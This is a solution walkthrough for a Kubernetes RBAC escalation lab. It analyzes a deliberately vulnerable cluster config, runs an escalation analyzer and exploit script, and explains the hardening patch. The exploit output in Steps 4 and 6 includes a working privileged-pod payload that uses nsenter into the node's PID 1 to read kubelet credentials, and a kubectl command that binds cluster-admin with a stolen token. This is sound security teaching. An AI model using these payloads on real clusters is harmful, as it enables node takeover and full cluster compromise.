# Solution — Lab 14a Kubernetes RBAC escalation analyzer

> **Spoiler warning.** This contains both escalation paths, the reasoning behind each graph edge, the patch, and a worked "add an edge" extension. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 45–75 minutes. **Where to run it:** any shell with Python 3 and PyYAML (Linux or macOS). If `python3 -c "import yaml"` fails, create the venv from LAB.md Setup and use `.venv/bin/python` instead of `python3` below. No cluster is needed: the analyzer reads the YAML. Outputs were captured with PyYAML 6.0.3. All commands run from the lab directory:
> `cd modules/14-containers-kubernetes/labs/rbac-escalation-analyzer`

---

## 1. The bug in one paragraph

In `vulnerable/cluster.yaml`, the internet-facing `frontend` Deployment runs as ServiceAccount `web/frontend`, whose token is automounted (line 19: no `automountServiceAccountToken: false`). Its Role `frontend-self-manage` (lines 21–35) grants `create pods` (line 29), `get/list secrets` (line 32) and `patch deployments` (line 35) in namespace `web`. Namespace `web` has no Pod Security Admission label (line 8), so it accepts privileged pods. Two consequences: (1) `create pods` + no PSA = a privileged `hostPID`/`hostPath: /` pod = **root on a node**; (2) `create pods` lets you run a pod **as any ServiceAccount in `web`**, including `deploy-bot`, whose ClusterRole `deployer` (lines 67–80) has `bind` on `clusterroles` plus `create clusterrolebindings` — so deploy-bot can bind itself to `cluster-admin`. Separately, `deploy-bot` has a legacy never-expiring token stored in Secret `deploy-bot-token` (lines 58–65), which frontend can read with `get secrets`. RCE in the web app becomes cluster-admin in two hops.

## 2. Background you need

- **A ServiceAccount token** is mounted into every pod at `/var/run/secrets/kubernetes.io/serviceaccount/token` unless automount is disabled. RCE in the pod = that identity.
- **RBAC is additive and has no "use SA" verb.** If you can create pods in namespace N, you can set `serviceAccountName` to any SA in N, and the kubelet mounts that SA's token for you. So `create pods in N` ⇒ *every* SA in N. `patch deployments` is equivalent: change the pod template.
- **Admission decides what the pod may contain.** Without PSA `restricted`/`baseline`, a pod can be privileged with `hostPID` and `hostPath: /` — that's node root (`nsenter -t 1` or `chroot /host`).
- **RBAC escalation prevention.** The API server refuses to let you create a binding to a role with more permissions than you hold — *unless* you have `bind` on that role (or `escalate` on roles). `bind` on `clusterroles` + `create clusterrolebindings` ⇒ bind `cluster-admin` to yourself.
- **Legacy SA token Secrets** (`type: kubernetes.io/service-account-token`) hold a token that never expires. Anyone who can read Secrets in that namespace gets the SA.

The analyzer turns these rules into a graph: nodes are identities (`sa:<ns>/<name>`) plus two goals, `NODE` and `CLUSTER-ADMIN`; edges are "if you are X you can become Y"; then it runs a breadth-first search from each internet-facing pod's SA.

Module README: [§5 Kubernetes architecture as an attack surface](../../README.md#5-kubernetes-architecture-as-an-attack-surface), [ServiceAccount tokens: legacy vs bound](../../README.md#serviceaccount-tokens-legacy-vs-bound), [§6 RBAC and privilege escalation](../../README.md#6-rbac-and-privilege-escalation), [§7 Pod Security Standards](../../README.md#7-pod-security-standards-and-admission-control).

## 3. Step-by-step walkthrough

### Step 1 — List frontend's permissions by hand

From the Role and RoleBinding (lines 21–49), `system:serviceaccount:web:frontend` can, **in namespace `web` only**:

```
Resources          Verbs
pods               get list watch create delete
secrets            get list
deployments.apps   get patch
```

That is what `kubectl auth can-i --list --as=system:serviceaccount:web:frontend -n web` would print (plus the default self-review permissions every identity has).

### Step 2 — Which permissions are escalation edges?

Ask of each: "does it let me run code as someone else, or change who I am?"

| Permission | Edge? | Why |
|---|---|---|
| `create pods` in `web` | **yes ×2** | → any SA in `web` (pick `serviceAccountName`); and with no PSA → `NODE` |
| `get/list secrets` in `web` | **yes** | → `deploy-bot` via the legacy token Secret |
| `patch deployments` in `web` | **yes** | Same as create pods: rewrite the template (privileged, other SA) |
| `get/list/watch/delete pods` | no | Reading/deleting pods is disruptive but doesn't change identity |

Then follow `deploy-bot`: its ClusterRole has `bind` on `clusterroles` + `create clusterrolebindings` → `CLUSTER-ADMIN`. (It also has `*` on all resources in the `""` and `apps` groups, which includes `nodes/proxy` → `NODE`, and `secrets` everywhere.)

### Step 3 — Run the analyzer

```bash
python3 analyzer/k8s_privesc.py vulnerable/; echo "rc=$?"
```

```
entry points: ['sa:web/frontend']

[!] sa:web/frontend ==> NODE
    0. RCE in Deployment/frontend -> token at /var/run/secrets/kubernetes.io/serviceaccount/token
    1. sa:web/frontend --[create pods in web; namespace PSA enforce='privileged' -> pod with privileged:true, hostPID, hostPath '/' -> chroot /host]--> NODE

[!] sa:web/frontend ==> CLUSTER-ADMIN
    0. RCE in Deployment/frontend -> token at /var/run/secrets/kubernetes.io/serviceaccount/token
    1. sa:web/frontend --[create pods in web with serviceAccountName=deploy-bot and read its token]--> sa:web/deploy-bot
    2. sa:web/deploy-bot --[create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)]--> CLUSTER-ADMIN
rc=1
```

**What it means.**

- **Entry point:** the only workload labelled `security.lab/internet-facing: "true"` is `Deployment/frontend`, and its token is automounted.
- **To NODE in one hop:** `create pods` in a namespace whose PSA level is `privileged` (the default when no label is set).
- **To CLUSTER-ADMIN in two hops:** become deploy-bot by creating a pod that runs as it, then use deploy-bot's `bind` + `create clusterrolebindings`.
- BFS returns the *shortest* path to each goal, not every path. Other paths exist (Step 4).

```
                         create pods (PSA none)
  sa:web/frontend ─────────────────────────────────────────────► NODE
        │  create pods, serviceAccountName=deploy-bot
        │  (or: get secret web/deploy-bot-token)
        ▼
  sa:web/deploy-bot ──bind clusterroles + create clusterrolebindings──► CLUSTER-ADMIN
                    └──get nodes/proxy (resources: "*") ──────────────► NODE
```

### Step 4 — Run the exploit (the attacker's view)

```bash
python3 exploit/escalate.py vulnerable/; echo "rc=$?"
```

```
[+] sa:web/frontend -> NODE
      sa:web/frontend --[create pods in web; namespace PSA enforce='privileged' -> pod with privileged:true, hostPID, hostPath '/' -> chroot /host]--> NODE
    payload:
      apiVersion: v1
      kind: Pod
      metadata: { name: debug-1, namespace: web }
      spec:
        hostPID: true
        hostNetwork: true
        containers:
        - name: x
          image: busybox:1.36
          command: ["nsenter","--target","1","--mount","--uts","--ipc","--net","--pid","--","sh","-c",
                    "cat /etc/kubernetes/kubelet.conf; sleep 1d"]
          securityContext: { privileged: true }
          volumeMounts: [ { name: host, mountPath: /host } ]
        volumes: [ { name: host, hostPath: { path: / } } ]

[+] sa:web/frontend -> CLUSTER-ADMIN
      sa:web/frontend --[create pods in web with serviceAccountName=deploy-bot and read its token]--> sa:web/deploy-bot
      sa:web/deploy-bot --[create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)]--> CLUSTER-ADMIN
    payload:
      kubectl --token "$STOLEN" create clusterrolebinding pwn --clusterrole=cluster-admin \
        --serviceaccount=web:deploy-bot

EXPLOIT SUCCEEDED
rc=0
```

The NODE payload explained: `hostPID: true` puts the container in the node's PID namespace, so PID 1 is the node's init. `privileged: true` grants all capabilities and devices. `nsenter --target 1 --mount --uts --ipc --net --pid` enters all of PID 1's namespaces — you are now a root shell on the node, and `cat /etc/kubernetes/kubelet.conf` reads the kubelet's credentials. The `hostPath: /` mount is a second route (`chroot /host`).

The ADMIN payload: with deploy-bot's token (`$STOLEN`, read from inside a pod you created with `serviceAccountName: deploy-bot`), one `kubectl create clusterrolebinding` gives deploy-bot `cluster-admin`. The API server allows it because deploy-bot has `bind` on clusterroles.

### Step 5 — Remove the `pods` rule: is there still a path?

Make a scratch copy with the `pods` rule commented out (the lab file is untouched):

```bash
T=$(mktemp -d); mkdir -p "$T/nopods"
python3 - vulnerable/cluster.yaml "$T/nopods/cluster.yaml" <<'EOF'
import sys
src = open(sys.argv[1]).read()
old = '''  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["get", "list", "watch", "create", "delete"]      # <-- create pods
'''
assert old in src
open(sys.argv[2], "w").write(src.replace(old, "".join("#" + l + "\n" for l in old.splitlines())))
EOF
python3 analyzer/k8s_privesc.py "$T/nopods"; echo "rc=$?"
```

```
entry points: ['sa:web/frontend']

[!] sa:web/frontend ==> NODE
    0. RCE in Deployment/frontend -> token at /var/run/secrets/kubernetes.io/serviceaccount/token
    1. sa:web/frontend --[patch deployments in web; namespace PSA enforce='privileged' -> pod with privileged:true, hostPID, hostPath '/' -> chroot /host]--> NODE

[!] sa:web/frontend ==> CLUSTER-ADMIN
    0. RCE in Deployment/frontend -> token at /var/run/secrets/kubernetes.io/serviceaccount/token
    1. sa:web/frontend --[patch deployments in web with serviceAccountName=deploy-bot and read its token]--> sa:web/deploy-bot
    2. sa:web/deploy-bot --[create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)]--> CLUSTER-ADMIN
rc=1
```

Still two paths. Note what the analyzer found first: not the secrets path that LAB.md mentions, but **`patch deployments`** — patching the frontend Deployment's pod template is just as good as creating a pod. Removing one verb rarely closes a path.

Now remove `deployments` too, so only `secrets` remains:

```bash
mkdir -p "$T/secretsonly"
python3 - vulnerable/cluster.yaml "$T/secretsonly/cluster.yaml" <<'EOF'
import sys
src = open(sys.argv[1]).read()
for old in ('''  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["get", "list", "watch", "create", "delete"]      # <-- create pods
''', '''  - apiGroups: ["apps"]
    resources: ["deployments"]
    verbs: ["get", "patch"]
'''):
    assert old in src
    src = src.replace(old, "".join("#" + l + "\n" for l in old.splitlines()))
open(sys.argv[2], "w").write(src)
EOF
python3 analyzer/k8s_privesc.py "$T/secretsonly" --json; echo "rc=$?"
```

```
[
  {
    "start": "sa:web/frontend",
    "entry": "RCE in Deployment/frontend -> token at /var/run/secrets/kubernetes.io/serviceaccount/token",
    "goal": "NODE",
    "steps": [
      [
        "sa:web/frontend",
        "read secret web/deploy-bot-token (legacy SA token)",
        "sa:web/deploy-bot"
      ],
      [
        "sa:web/deploy-bot",
        "get nodes/proxy -> kubelet API /exec on any pod on any node",
        "NODE"
      ]
    ]
  },
  {
    "start": "sa:web/frontend",
    "entry": "RCE in Deployment/frontend -> token at /var/run/secrets/kubernetes.io/serviceaccount/token",
    "goal": "CLUSTER-ADMIN",
    "steps": [
      [
        "sa:web/frontend",
        "read secret web/deploy-bot-token (legacy SA token)",
        "sa:web/deploy-bot"
      ],
      [
        "sa:web/deploy-bot",
        "create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)",
        "CLUSTER-ADMIN"
      ]
    ]
  }
]
rc=1
```

With *only* `get secrets` left, frontend reads the legacy `deploy-bot-token` Secret and becomes deploy-bot. And deploy-bot reaches NODE through `nodes/proxy` (its ClusterRole's `resources: ["*"]` in the core group includes the `nodes/proxy` subresource → kubelet API `/exec` on any pod). Every one of frontend's three rules is independently enough.

### Step 6 — The patched cluster

```bash
python3 analyzer/k8s_privesc.py patched/; echo "rc=$?"
python3 exploit/escalate.py patched/; echo "rc=$?"
```

```
entry points: ['sa:web/frontend']
no escalation path to NODE or CLUSTER-ADMIN from internet-facing workloads
rc=0
[-] the stolen token leads nowhere interesting
EXPLOIT FAILED
rc=1
```

The frontend is still an entry point (its token is still mounted, because it reads a ConfigMap), but it leads nowhere.

### Step 7 — Extend the analyzer with a new edge

A real edge the analyzer doesn't model: **`patch pods/ephemeralcontainers`** — what `kubectl debug` uses. An ephemeral container runs inside an existing pod and can read that pod's mounted SA token. So it's like `pods/exec`: you become the SA of any running pod in the namespace.

Wrap the analyzer's `edges()` (no edits to the lab code):

```bash
mkdir -p "$T/ephemeral"
cat > "$T/ext.py" <<'EOF'
import sys
sys.path.insert(0, "analyzer")
import k8s_privesc as kp

_orig_edges = kp.edges
def edges(c, ident):
    yield from _orig_edges(c, ident)
    # NEW EDGE: patch pods/ephemeralcontainers (kubectl debug) -> run a container inside a running pod,
    # which shares the pod's ServiceAccount token
    for ns in sorted(c.namespaces()):
        if c.can(ident, "patch", "", "pods/ephemeralcontainers", ns) or \
           c.can(ident, "update", "", "pods/ephemeralcontainers", ns):
            for w in c.workloads:
                if w["metadata"].get("namespace", "default") == ns:
                    sa, mounted = c.automounted(w)
                    if mounted:
                        yield f"sa:{sa}", f"kubectl debug {w['kind']}/{w['metadata']['name']} (ephemeral container) and read its token"
kp.edges = edges
kp.main()
EOF
cat > "$T/ephemeral/cluster.yaml" <<'EOF'
apiVersion: v1
kind: Namespace
metadata: { name: shop, labels: { pod-security.kubernetes.io/enforce: restricted } }
---
apiVersion: v1
kind: ServiceAccount
metadata: { name: storefront, namespace: shop }
---
apiVersion: v1
kind: ServiceAccount
metadata: { name: payments, namespace: shop }
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata: { name: storefront-debug, namespace: shop }
rules:
  - apiGroups: [""]
    resources: ["pods/ephemeralcontainers"]
    verbs: ["patch"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: { name: storefront-debug, namespace: shop }
subjects: [ { kind: ServiceAccount, name: storefront, namespace: shop } ]
roleRef: { apiGroup: rbac.authorization.k8s.io, kind: Role, name: storefront-debug }
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: { name: payments-admin }
subjects: [ { kind: ServiceAccount, name: payments, namespace: shop } ]
roleRef: { apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: cluster-admin }
---
apiVersion: apps/v1
kind: Deployment
metadata: { name: storefront, namespace: shop, labels: { security.lab/internet-facing: "true" } }
spec:
  template:
    spec:
      serviceAccountName: storefront
      containers: [ { name: web, image: ghcr.io/acme/storefront:2.0 } ]
---
apiVersion: apps/v1
kind: Deployment
metadata: { name: payments, namespace: shop }
spec:
  template:
    spec:
      serviceAccountName: payments
      containers: [ { name: api, image: ghcr.io/acme/payments:3.1 } ]
EOF
echo "-- original analyzer"; python3 analyzer/k8s_privesc.py "$T/ephemeral"; echo "rc=$?"
echo "-- extended analyzer"; python3 "$T/ext.py" "$T/ephemeral"; echo "rc=$?"
echo "-- extended on lab patched"; python3 "$T/ext.py" patched; echo "rc=$?"
```

```
-- original analyzer
entry points: ['sa:shop/storefront']
no escalation path to NODE or CLUSTER-ADMIN from internet-facing workloads
rc=0
-- extended analyzer
entry points: ['sa:shop/storefront']

[!] sa:shop/storefront ==> NODE
    0. RCE in Deployment/storefront -> token at /var/run/secrets/kubernetes.io/serviceaccount/token
    1. sa:shop/storefront --[kubectl debug Deployment/payments (ephemeral container) and read its token]--> sa:shop/payments
    2. sa:shop/payments --[get nodes/proxy -> kubelet API /exec on any pod on any node]--> NODE

[!] sa:shop/storefront ==> CLUSTER-ADMIN
    0. RCE in Deployment/storefront -> token at /var/run/secrets/kubernetes.io/serviceaccount/token
    1. sa:shop/storefront --[kubectl debug Deployment/payments (ephemeral container) and read its token]--> sa:shop/payments
    2. sa:shop/payments --[wildcard '*' on '*' cluster-wide]--> CLUSTER-ADMIN
rc=1
-- extended on lab patched
entry points: ['sa:web/frontend']
no escalation path to NODE or CLUSTER-ADMIN from internet-facing workloads
rc=0
```

The original analyzer misses it (a false negative); the extended one finds it, even though `shop` enforces PSA `restricted` — RBAC edges don't care about admission. It stays quiet on the patched lab cluster. Replacing `kp.edges` works because `find_paths` looks up `edges` in the module's globals at call time.

## 4. The exploit, explained line by line

`exploit/escalate.py` is a thin wrapper over the analyzer:

```python
c = Cluster(load(sys.argv[1:]))
paths = find_paths(c)
```
Same graph search as the analyzer. On a real cluster the attacker would get the same information with `kubectl auth can-i --list --token=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)`.

```python
if p["goal"] == NODE:
    ns = p["steps"][-1][1].split(" in ")[1].split(";")[0]
    print("    payload:\n" + ... NODE_PAYLOAD.format(n=1, ns=ns) ...)
else:
    print("    payload:\n      " + ADMIN_PAYLOAD.format(sa=last_src.split(':', 1)[1].replace('/', ':')))
```
Turns each path into what you'd actually `kubectl apply`. The namespace is parsed out of the edge description (`"create pods in web; ..."`).

Inside the analyzer, the key pieces are:

```python
def can(self, ident, verb, group, resource, ns=None, name=None):
    for r, scope in self.rules_for(ident):          # every rule from every binding of ident
        if scope is not None and ns is not None and scope != ns: continue   # RoleBinding = one ns
        if scope is not None and ns is None: continue                       # cluster question
        ... "*" or exact match on apiGroups, resources, verbs; resourceNames if present
```
A small RBAC evaluator. ClusterRoleBindings have `scope=None` (all namespaces). `resourceNames` restricts to named objects — which is why patched frontend's `configmaps` grant is harmless.

```python
for grp, res in sorted(WORKLOAD_RES):              # pods, deployments, daemonsets, jobs, ...
    for verb in ("create", "patch", "update"):
        if c.can(ident, verb, grp, res, ns): how = f"{verb} {res} in {ns}"
if how:
    if c.psa_level(ns) == "privileged": yield NODE, ...
    for sa in c.sas_in(ns): yield f"sa:{sa}", ...
```
The "workload creation" edge: any way of getting a pod created in `ns` yields every SA in `ns`, plus NODE when admission is permissive. `psa_level` defaults to `privileged` when the namespace has no `enforce` label — exactly Kubernetes' default.

```python
if c.can(ident, "bind", "rbac.authorization.k8s.io", "clusterroles") and \
        c.can(ident, "create", "rbac.authorization.k8s.io", "clusterrolebindings"):
    yield ADMIN, "create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)"
```
The RBAC-escalation edge.

`find_paths` runs BFS from each entry point with a `prev` map, then walks back from `NODE`/`CLUSTER-ADMIN` to print the path.

## 5. The fix, explained

```diff
 kind: Namespace
 metadata:
   name: web
-  labels: {}
+  labels:
+    pod-security.kubernetes.io/enforce: restricted
+    pod-security.kubernetes.io/enforce-version: latest
+    pod-security.kubernetes.io/warn: restricted
+    pod-security.kubernetes.io/audit: restricted
 (ci namespace also gets enforce: restricted)

 kind: Role
-  name: frontend-self-manage
+  name: frontend-read-config
 rules:
-  - resources: ["pods"]         verbs: ["get","list","watch","create","delete"]
-  - resources: ["secrets"]      verbs: ["get","list"]
-  - resources: ["deployments"]  verbs: ["get","patch"]
+  - resources: ["configmaps"]   resourceNames: ["frontend-config"]   verbs: ["get","watch"]

 kind: ServiceAccount   deploy-bot
-  namespace: web
+  namespace: ci
+automountServiceAccountToken: false
-kind: Secret  deploy-bot-token  (type: kubernetes.io/service-account-token)     ← deleted

-kind: ClusterRole  deployer:  ""/apps "*" "*";  create (cluster)rolebindings;  bind clusterroles
+kind: Role  deployer (namespace web):  deployments get/list/patch/update;  configmaps,services get/list/create/update/patch
-kind: ClusterRoleBinding
+kind: RoleBinding (namespace web) → subject ci/deploy-bot

 Deployment frontend:
+  securityContext: runAsNonRoot, runAsUser 10001, seccompProfile RuntimeDefault
+  container: allowPrivilegeEscalation false, readOnlyRootFilesystem, drop ALL
-  image: ghcr.io/acme/frontend:1.4.2
+  image: ghcr.io/acme/frontend@sha256:...
```

| Change | Edge removed | Why |
|---|---|---|
| PSA `restricted` on `web` | `create pods → NODE` for **anyone** | Admission rejects privileged, hostPath, hostPID, root. The next RBAC mistake no longer means node takeover. |
| frontend: one ConfigMap by name | frontend → any SA, → deploy-bot | No pods, deployments or secrets. It never needed them; restarts belong to CI. |
| Delete the legacy token Secret | secrets → deploy-bot | CI gets short-lived tokens (OIDC federation / TokenRequest, Module 15). |
| deploy-bot moved to `ci` | "any SA in web" no longer includes deploy-bot | Even someone who could create pods in `web` can't run as an SA in `ci`. |
| Namespaced Role, no RBAC verbs, no secrets | deploy-bot → CLUSTER-ADMIN, → NODE (nodes/proxy) | It can roll out Deployments in `web` and nothing else. |
| `automountServiceAccountToken: false` on deploy-bot | — | Defence in depth: no pod accidentally carries its token. |
| Hardened pod spec | — | Satisfies `restricted`, so the app still deploys under the new PSA level. |

**Residual risk (as LAB.md notes):** deploy-bot can still `patch deployments` in `web`, so it can run any image as any SA in `web`. With PSA `restricted` that's not node takeover, but it is code execution as `web/frontend`. Acceptable only because CI *is* the deploy boundary.

**What it does NOT cover:**

- Kernel/runtime CVEs from a restricted pod (seccomp `RuntimeDefault` cuts a lot, not all).
- Credentials on the node itself (cloud metadata at 169.254.169.254 — block it with NetworkPolicy; see Lab 13b).
- Over-privileged DaemonSets (CNI, logging, monitoring) that already run everywhere.
- Edges the analyzer doesn't model: ephemeral containers (Step 7), `aggregationRule` roles, CSR approval, webhook configuration changes, `Group` subjects beyond `system:serviceaccounts*`.

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== exploit vs vulnerable
[+] sa:web/frontend -> NODE
      sa:web/frontend --[create pods in web; namespace PSA enforce='privileged' -> pod with privileged:true, hostPID, hostPath '/' -> chroot /host]--> NODE
    payload:
      apiVersion: v1
...
[+] sa:web/frontend -> CLUSTER-ADMIN
      sa:web/frontend --[create pods in web with serviceAccountName=deploy-bot and read its token]--> sa:web/deploy-bot
      sa:web/deploy-bot --[create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)]--> CLUSTER-ADMIN
    payload:
      kubectl --token "$STOLEN" create clusterrolebinding pwn --clusterrole=cluster-admin \
        --serviceaccount=web:deploy-bot

EXPLOIT SUCCEEDED
== exploit vs patched
[-] the stolen token leads nowhere interesting
EXPLOIT FAILED
PASS
rc=0
```

`test.sh` also checks that the analyzer's output on `vulnerable/` contains **both** `NODE` and `CLUSTER-ADMIN`. If PyYAML isn't importable, it creates `.venv/` and installs `requirements.txt` first (that needs network access to PyPI once).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `PyYAML missing: python3 -m venv .venv ...` | No PyYAML in your Python | Follow the message, then use `.venv/bin/python` |
| `yaml.constructor.ConstructorError` or no objects loaded from your own YAML | Missing `---` between documents, or tabs for indentation | One object per document, spaces only |
| Your patch still has a NODE path | You removed the RBAC grants but left the namespace without PSA, and *some* identity can still create workloads | Add `pod-security.kubernetes.io/enforce: restricted` |
| Your patch still has a CLUSTER-ADMIN path via secrets | Legacy `deploy-bot-token` Secret still exists in a namespace frontend can read | Delete it; use short-lived tokens |
| Deploy bot "lost" the ability to roll out | You removed `patch deployments` from the bot | The bot keeps `deployments get/list/patch/update` in `web`; it's frontend that loses it |
| `entry points: none` on your own fixture | Workload lacks `security.lab/internet-facing: "true"` (as a **string**), or automount disabled | Quote `"true"`; check `automountServiceAccountToken` |
| Your new edge never fires | You defined it in a copy but `find_paths` still uses the original | Replace `k8s_privesc.edges` before calling `main()` (Step 7) |

## 8. Check your understanding

<details><summary>1. Why is <code>create pods</code> in a namespace equivalent to "become any ServiceAccount in that namespace"?</summary>

The pod spec chooses `serviceAccountName`, the kubelet mounts that SA's token, and RBAC only checks that you may create pods — there is no "use this SA" verb. So you can always run a pod as any SA in the namespace and read its token from inside.
</details>

<details><summary>2. Frontend's Role had three dangerous rules. After you remove <code>pods</code>, which rule did the analyzer use next, and why is it equivalent?</summary>

`patch deployments`. Patching a Deployment's pod template (image, command, `serviceAccountName`, `securityContext`) makes the controller create new pods to your spec — the same power as creating pods.
</details>

<details><summary>3. What exactly does <code>bind</code> on <code>clusterroles</code> allow, and why is it needed for this attack?</summary>

RBAC's escalation prevention normally refuses to let you create a binding to a role that grants more than you already hold. `bind` on a role exempts you from that check for that role. With `bind` on all clusterroles and `create clusterrolebindings`, you can bind `cluster-admin` to yourself.
</details>

<details><summary>4. Why does the patch add PSA <code>restricted</code> even though frontend can no longer create pods?</summary>

Defence in depth. PSA breaks the "create pods → NODE" edge for *every* identity that can create workloads in `web` (deploy-bot, a future over-granted role, a compromised CI). The next RBAC mistake then gives SA-level access, not node root.
</details>

<details><summary>5. The patched deploy-bot can still patch Deployments in <code>web</code>. What can an attacker who steals its token do, and what limits it?</summary>

Run arbitrary images in `web` as any SA there (code execution as `web/frontend`). PSA `restricted` prevents node escape, and the bot has no RBAC, Secrets or cluster-wide permissions. Further limits: short-lived tokens, image signature policy at admission, and alerting on deployments not made by the pipeline.
</details>
